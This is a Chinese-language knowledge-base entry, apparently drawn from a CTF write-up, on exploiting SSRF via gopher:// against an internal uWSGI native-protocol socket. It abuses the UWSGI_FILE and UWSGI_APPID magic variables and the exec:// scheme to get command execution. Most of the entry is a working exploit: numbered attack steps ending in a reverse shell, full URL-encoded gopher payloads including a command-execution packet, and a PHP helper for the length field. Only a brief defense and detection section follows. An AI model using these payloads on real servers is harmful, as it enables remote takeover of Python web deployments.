---
id: web-generic-ssrf-gopher-uwsgi-protocol-uwsgi-file-appid-rce
title: gopher SSRF 打 uWSGI 原生协议 socket：UWSGI_FILE 魔术变量把可控文件当 WSGI 应用加载（exec:// 直接执行命令），UWSGI_APPID 绕过挂载限制，512 字节限制下手算包头长度
type: scenario
domain: web
path: web/generic/ssrf
technique: gopher-uwsgi-protocol-uwsgi-file-appid-rce
tags:
- ssrf
- gopher
- uwsgi
- python
- rce
- magic-variable
- internal-service
- protocol-craft
- django
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1389
  verified_at: '2026-12-19T17:04:15+08:00'
  notes: 已对照原文及5张图核对：uWSGI 原生协议包结构、UWSGI_FILE/UWSGI_APPID/exec://、512 字节限制与长度字节现算、本地/远程回显与反弹 shell 均一致；已修正 PoC 中 size=%FA 与裁剪后头长度不匹配的问题（恢复原文四个头并注明须重算）；无赛事名/URL/文章ID；无 CVE；未验证点：原文未给 uWSGI 受影响版本。
url: /docs/web/generic/ssrf/web-generic-ssrf-gopher-uwsgi-protocol-uwsgi-file-appid-rce/
draft: false
kb_aliases:
- uWSGI 协议 gopher
- UWSGI_FILE RCE
- UWSGI_APPID
- gopher 打 uWSGI 8000
- uWSGI 魔术变量
- uwsgi gopher SSRF
- UWSGI_FILE exec scheme
---

## 一句话结论

`uwsgi --socket 0.0.0.0:8000` 监听的是 uWSGI 自己的二进制协议而不是 HTTP；只要 SSRF 能用 `gopher://` 发原始字节，就能按协议构造一个 WSGI 请求包，用请求头 `UWSGI_FILE` 指定让 uWSGI 当动态应用加载的文件（文件内容可控则直接 RCE），或用 `UWSGI_FILE=exec://<命令>` 直接命令执行；远程加载不成功时加 `UWSGI_APPID` 头可绕过 `SCRIPT_NAME`/VirtualHosting 的挂载限制。当 URL 字段限制 512 字节时要精简请求头并手算包头的 2 字节长度字段。

## 原理

- 部署信息来自源码（`server.sh`）：`exec uwsgi --socket 0.0.0.0:8000 --module <project>.wsgi --chdir ${BASE_DIR} --uid nobody --gid nogroup ... --workers 10`。`--socket` 端口说的是 uWSGI 原生协议，不是 HTTP；普通 HTTP 请求打过去无效，必须构造 uWSGI 包。
- uWSGI 原生协议包结构（modifier1=0 表示普通 WSGI 请求）：
  ```text
  +-----------+-----------+-----------+-----------+-----------+
  | modifier1 | size low  | size high | modifier2 | headers...|
  |  1 byte   |  2 bytes little-endian   |  1 byte   | key/value |
  +-----------+-----------+-----------+-----------+-----------+
  每个头 = key_len(2B LE) + key + val_len(2B LE) + value
  ```
  原文 payload 以 `%00`（modifier1）开头，紧跟 2 字节小端数据长度（其后全部头的总字节数），再跟 `%00`（modifier2），随后是 `REQUEST_METHOD`、`QUERY_STRING`、`HTTP_HOST` 等 uwsgi_params 键值对。
- `UWSGI_FILE`：uWSGI 魔术变量，指定一个文件作为新的动态应用（WSGI app）加载；若该文件内容由攻击者控制（例如上文“URL 下载功能”把反弹 shell 的 .py 原样落盘到 media 目录），uWSGI 加载它即执行其中的代码。
- `UWSGI_APPID`：原文在本地用 `UWSGI_FILE` 能执行、照搬到题目却返回 500 后翻文档找到的另一个魔术变量——其作用是绕过 `SCRIPT_NAME` 和 `VirtualHosting`，让用户在没有限制的情况下选择挂载点；如果应用不在内部列表里，就加载它。远程 payload 加上 `UWSGI_APPID: <任意值>` 后成功。
- `exec://` scheme：uWSGI 程序默认支持的 scheme 里有 `exec`，所以 `UWSGI_FILE` 的值可直接写 `exec://<命令>` 不用先落盘（例：`exec://touch /tmp/ccc; echo test`），是最短路径；公开 uwsgi-rce 脚本可自动生成这种原始数据包。
- 512 字节限制：URL 表单 `CharField(max_length=512)` 卡住长度。原始带全套 `QUERY_STRING`/`DOCUMENT_ROOT`/`REMOTE_ADDR`/`REQ` 等头的包超长，需要裁剪到最少头（如 `QUERY_STRING`、`REQUEST_METHOD`、`UWSGI_APPID`、`UWSGI_FILE`、`HTTP_HOST`、`HTTP_USER_AGENT`、`HTTP_ACCEPT`）。同时 `size` 字段必须等于实际数据长度：原文发现包头第二字节（`%00` 之后那个字节）就是整包长度，用 PHP `urlencode(chr(strlen(urldecode('<payload>'))))` 现算得到 `%E4` / `%FA` 等长度字节再拼进 URL。
- 回显/结果：请求后 uWSGI 往往回 `HTTP/1.1 500 Internal Server Error` 并 `Connection reset by peer`，但被加载的文件/命令已经执行——用反弹 shell 或回连端口确认。

## 触发条件

- 存在能发 `gopher://`（任意原始 TCP 字节）的 SSRF，且可达内网/本机 uWSGI 的 `--socket` 端口（如 127.0.0.1:8000）。
- uWSGI 以原生协议 `--socket` 监听（不是 `--http`），且没有来源限制（uWSGI 本身通常无鉴权）。
- 用 `UWSGI_FILE` 加载文件时：存在一个 uWSGI 可读、内容可控的文件路径（如站点的 media 下载目录 uuid 文件）；若 `SCRIPT_NAME`/VirtualHosting 限制导致不加载，需再加 `UWSGI_APPID`。
- 用 `exec://` 时：uWSGI 默认 schemes 支持 `exec`（原文称默认即有）。
- SSRF 入口对 URL 长度有限制（如 512 字节）时，需要裁剪头并自算包头 `size`。

## 利用步骤

1. 从 `server.sh` 确认 `uwsgi --socket 0.0.0.0:8000` 与运行账号（`--uid nobody`）。
2. 通过站点的 URL 下载功能，把反弹 shell 的 .py（或写文件命令脚本）下载到 media 目录，得到绝对路径 `/usr/src/<project>/media/<Y>/<m>/<d>/<uuid>`。
3. 构造 uWSGI 协议包：`modifier1=0x00` + `size`（2B LE，其后所有头总长）+ `modifier2=0x00`，头和值按 `key_len(2B LE) + key + val_len(2B LE) + value` 排列；包含 `REQUEST_METHOD=GET`、`QUERY_STRING=`、`UWSGI_APPID=<任意名>`、`UWSGI_FILE=<下载文件绝对路径>`、`HTTP_HOST=localhost:8000`、`HTTP_USER_AGENT=curl/7.55.1`、`HTTP_ACCEPT=*/*` 等。
4. 对整个包做 URL 编码，拼成 `gopher://127.0.0.1:8000/_<encoded>` 提交到 url 参数（原表单限制 512 字节，所以头要精简、包长要重算）。
5. 本地复现：起本地 uwsgi（`--socket`），`tcpdump -i lo port 8001 -w dump.pcap` 或 nc 抓包看原始字节；确认 `UWSGI_FILE` 指向的文件被执行（touch 文件出现 / 反弹 shell 回连）。
6. 远程第一次只带 `UWSGI_FILE` 可能 500 不生效（本地能成）：此时在头里加 `UWSGI_APPID`（值任意，如 `testxdd`）再发。
7. 最终拿到反弹 shell，读 flag（`./readflag`）。
8. 更简做法：不落文件，直接 `UWSGI_FILE=exec://<命令>`（参考公开的 uwsgi-rce 原始包）。

## PoC

精简后带 `UWSGI_APPID` 的最终 gopher（原文，路径已泛化；注意原文 `size=%FA`=250 对应含 QUERY_STRING/REQUEST_METHOD/CONTENT_TYPE/CONTENT_LENGTH 全套头 250 字节，裁掉这些头或改路径后必须重算，不能照抄 %FA）：

```text
gopher://127.0.0.1:8000/_%00%FA%00%00%0C%00QUERY_STRING%00%00%0E%00REQUEST_METHOD%03%00GET%0C%00CONTENT_TYPE%00%00%0E%00CONTENT_LENGTH%00%00%0B%00UWSGI_APPID%07%00testxdd%0A%00UWSGI_FILE%44%00/usr/src/<project>/media/2018/12/04/<uuid>%09%00HTTP_HOST%0E%00localhost%3A8000%0F%00HTTP_USER_AGENT%0B%00curl%2F7.55.1%0B%00HTTP_ACCEPT%03%00%2A/%2A
```

- 首 4 字节：`%00` modifier1、`%FA%00` size=0x00FA（=250）、`%00` modifier2；原文这套头共 250 字节恰好等于 `size`，路径/uuid 泛化后为占位长度，实际发送须按真实字节数重算；
- `%0C%00 QUERY_STRING %00%00`、`%0E%00 REQUEST_METHOD %03%00 GET`、`%0C%00 CONTENT_TYPE %00%00`、`%0E%00 CONTENT_LENGTH %00%00`、`%0B%00 UWSGI_APPID %07%00 testxdd`、`%0A%00 UWSGI_FILE %44%00 <68 字节路径>`、`%09%00 HTTP_HOST %0E%00 localhost:8000` 等；
- 路径值长度 `0x44` 恰好是 ASCII `D`，原文文本里写作 `UWSGI_FILE` 后紧跟 `D%00`，别误当成 key 名叫 `UWSGI_FILED`。

长度字段的现算（原文用 PHP）：

```php
<?php
echo urlencode(chr(strlen(urldecode('%0C%00QUERY_STRING%00%00%0E%00REQUEST_METHOD%03%00GET%0C%00CONTENT_TYPE%00%00%0E%00CONTENT_LENGTH%00%00%0B%00UWSGI_APPID%07%00testxdd%0A%00UWSGI_FILE%44%00/usr/src/<project>/media/2018/12/03/<uuid>%09%00HTTP_HOST%0E%00localhost%3A8000%0F%00HTTP_USER_AGENT%0B%00curl/7.55.1%0B%00HTTP_ACCEPT%03%00%2A/%2A')));
?>
```

`UWSGI_FILE=exec://` 直接命令执行（公开的 uwsgi-rce 原始包）：

```text
%00%DF%00%00%0E%00REQUEST_METHOD%03%00GET%09%00HTTP_HOST%09%00127.0.0.1%09%00PATH_INFO%08%00%2Ftestapp%0B%00SERVER_NAME%09%00127.0.0.1%0F%00SERVER_PROTOCOL%08%00HTTP%2F1.1%0C%00QUERY_STRING%00%00%0B%00SCRIPT_NAME%08%00%2Ftestapp%0A%00UWSGI_FILE%20%00exec%3A%2F%2Ftouch%20%2Ftmp%2Fccc%3B%20echo%20test%0B%00REQUEST_URI%08%00%2Ftestapp
```

即 `UWSGI_FILE` 的值是 `exec://touch /tmp/ccc; echo test`（长度 32=`%20`）。

本地抓包命令：

```text
tcpdump -i lo port 8001 -w dump.pcap
```

## 变体与关联

- 前置原语：[[web-generic-ssrf-pycurl-url-download-file-proc-mounts-source-disclosure]]（URL 下载 pycurl SSRF：`file://` 读源码拿到 `server.sh`，并可把可控 .py 落盘 media）。
- 同类 gopher 打内网服务：[[web-generic-ssrf-gopher-fastcgi-fpm-auto-prepend]]（FastCGI/PHP-FPM `PHP_VALUE` 注入）、[[web-generic-ssrf-gopher-post-internal-post-endpoint]]、[[web-generic-ssrf-curl-gopher-loopback-admin]]。
- 变体：uWSGI 某些部署用 `--http-socket`（HTTP 协议，可直接 HTTP 打）；还有 `UWSGI_SCHEME`（原文抓包头之一，用于指定 scheme）与 `SCRIPT_NAME` 挂钩的内部 app 列表——按同一协议包可改头探索。
- 边界：`--uid nobody` 下命令以 nobody 运行；`exec://` 依赖 uWSGI 默认 schemes 含 exec（原文结论，具体以目标版本文档为准）；`size` 字段必须是其后数据的真实长度，否则请求被丢弃；gopher 的 URL 长度限制来自应用本身（此处 512）。

## 检测与防御

- 不让 SSRF 触达内网/环回：URL 下载功能做协议白名单（禁 `file://`/`gopher://`）、DNS 解析后校验 IP，ssrf 防护。
- uWSGI 不要用 `--socket` 暴露给可被 SSRF 触达的网段：改为 unix socket 或 `--http-socket` + 鉴权前置；不同时给 `--uid nobody` 可读的 web 可写目录。
- 禁用/收紧魔术变量：uWSGI 可用 `--ignore-sigpipe` 等无关；重点是不要把 web 可写（media）目录作为可加载路径、设置 `--chdir` 限制、不启用 `exec` scheme（用 `--dynamic-apps` 白名单/`--app` 限制）。
- 检测：日志中出现 `gopher://`；uWSGI 访问日志/进程异常加载文件或 500 + connection reset；对 `UWSGI_FILE`/`UWSGI_APPID` 头出现在非预期来源的监控。
